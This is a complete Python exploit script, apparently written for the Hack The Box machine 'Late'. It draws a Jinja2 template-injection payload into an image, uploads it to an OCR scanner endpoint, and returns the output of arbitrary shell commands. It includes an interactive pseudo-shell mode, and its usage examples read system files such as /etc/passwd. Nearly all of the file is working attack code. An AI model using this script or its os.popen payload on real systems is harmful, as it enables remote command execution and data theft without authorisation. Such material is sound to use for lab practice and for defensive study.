#!/usr/bin/env python3
import sys
import argparse
import requests
from PIL import Image, ImageDraw, ImageFont
from pathlib import Path
import tempfile
import os
import re
import html

class SSTIExploit:
    def __init__(self, target_url, output_image="exploit.jpg", silent=False):
        self.target_url = target_url
        self.output_image = output_image
        self.silent = silent
    
    def create_image(self, text, width=1200, height=300, font_size=20):
        """Create a JPG image with the given text."""
        img = Image.new('RGB', (width, height), color='white')
        draw = ImageDraw.Draw(img)
        
        try:
            font = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono.ttf", font_size)
        except:
            try:
                font = ImageFont.truetype("/System/Library/Fonts/Monaco.dfont", font_size)
            except:
                font = ImageFont.load_default()
        
        draw.text((20, 20), text, fill='black', font=font)
        img.save(self.output_image)
        
        if not self.silent:
            print(f"[+] Image created: {self.output_image}")
            print(f"[+] Text in image: {text}")
    
    def send_image(self):
        """Send the image to the target URL via multipart POST."""
        if not Path(self.output_image).exists():
            if not self.silent:
                print(f"[-] Image file {self.output_image} not found")
            return False
        
        if not self.silent:
            print(f"[*] Sending image to {self.target_url}")
        
        with open(self.output_image, 'rb') as f:
            files = {'file': (self.output_image, f, 'image/png')}
            headers = {
                'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'
            }
            
            try:
                response = requests.post(self.target_url, files=files, headers=headers, timeout=10)
                
                if not self.silent:
                    print(f"[+] Status Code: {response.status_code}")
                
                # Process response: strip HTML tags and whitespace
                processed_response = self.process_response(response.text)
                
                if not self.silent:
                    print(f"[+] Response + cleaning string:\n{processed_response}\n")
                else:
                    print(processed_response)
                
                return True
            except requests.exceptions.RequestException as e:
                if not self.silent:
                    print(f"[-] Connection error: {e}")
                else:
                    print(f"Error: {e}")
                return False
    
    def process_response(self, text):
        """Strip HTML tags and trim whitespace from response."""
        # Remove <p> tags
        text = re.sub(r'</?p>', '', text)
        # Remove other HTML tags if present
        text = re.sub(r'<[^>]+>', '', text)
        # Decode HTML entities
        text = html.unescape(text)
        # Strip whitespace
        text = text.strip()
        return text
    
    def cleanup(self):
        """Remove temporary image file."""
        if Path(self.output_image).exists():
            Path(self.output_image).unlink()
            if not self.silent:
                print(f"[*] Temporary file removed")

def build_ssti_payload(command):
    """Build a Jinja2 SSTI payload to execute a command."""
    payload = f"{{{{url_for.__globals__['os'].popen('{command}').read()}}}}"
    return payload

def interactive_mode(args):
    """Interactive shell mode."""
    print("[*] Entering interactive mode. Type 'exit' to quit.\n")
    
    exploit = SSTIExploit(args.url, args.output, silent=True)
    
    try:
        while True:
            try:
                command = input("Sending> ").strip()
                
                if command.lower() == 'exit':
                    print("[*] Exiting interactive mode")
                    break
                
                if not command:
                    continue
                
                payload = build_ssti_payload(command)
                exploit.create_image(payload)
                exploit.send_image()
                exploit.cleanup()
                
            except KeyboardInterrupt:
                print("\n[*] Interrupted by user")
                break
    except EOFError:
        print("\n[*] Exiting interactive mode")

def main():
    parser = argparse.ArgumentParser(
        description="SSTI exploit via image OCR",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 exploit.py -u http://images.late.htb/scanner --raw "{{ 7*7 }}"
  python3 exploit.py -u http://images.late.htb/scanner --command "id"
  python3 exploit.py -u http://images.late.htb/scanner --command "cat /etc/passwd"
  python3 exploit.py -u http://images.late.htb/scanner --interactive
        """
    )
    
    parser.add_argument('-u', '--url', required=True, help='Target URL (e.g., http://images.late.htb/scanner)')
    parser.add_argument('-o', '--output', default='exploit.jpg', help='Output image filename (default: exploit.jpg)')
    
    mode_group = parser.add_mutually_exclusive_group(required=True)
    mode_group.add_argument('--raw', help='Send raw payload as-is (e.g., "{{ 7*7 }}")')
    mode_group.add_argument('--command', help='Wrap command in SSTI payload and execute')
    mode_group.add_argument('--interactive', action='store_true', help='Interactive shell mode')
    
    args = parser.parse_args()
    
    # Handle interactive mode
    if args.interactive:
        interactive_mode(args)
        return
    
    # Determine payload
    if args.raw:
        payload = args.raw
        print("[*] Mode: RAW (no SSTI wrapping)")
    else:
        payload = build_ssti_payload(args.command)
        print(f"[*] Mode: COMMAND EXECUTION")
        print(f"[*] Command: {args.command}")
    
    print(f"[*] Target: {args.url}\n")
    
    # Execute exploit
    exploit = SSTIExploit(args.url, args.output)
    exploit.create_image(payload)
    exploit.send_image()
    exploit.cleanup()

if __name__ == "__main__":
    main()